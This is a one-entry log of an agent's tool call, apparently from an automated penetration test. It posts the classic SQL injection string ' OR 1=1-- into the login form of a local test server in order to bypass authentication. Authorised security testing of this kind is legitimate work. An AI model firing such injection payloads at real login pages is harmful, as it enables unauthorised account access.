# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, check if response differs from baseline error message","directly_call_identifier":"universal_password_sqli","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"username=' OR 1=1--\u0026password=' OR 1=1--","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32780/login.php"},"next_movements":[{"content":"登录认证绕过测试（当前子任务1-2）","id":"auth_bypass_test","op":"add"}]}
```

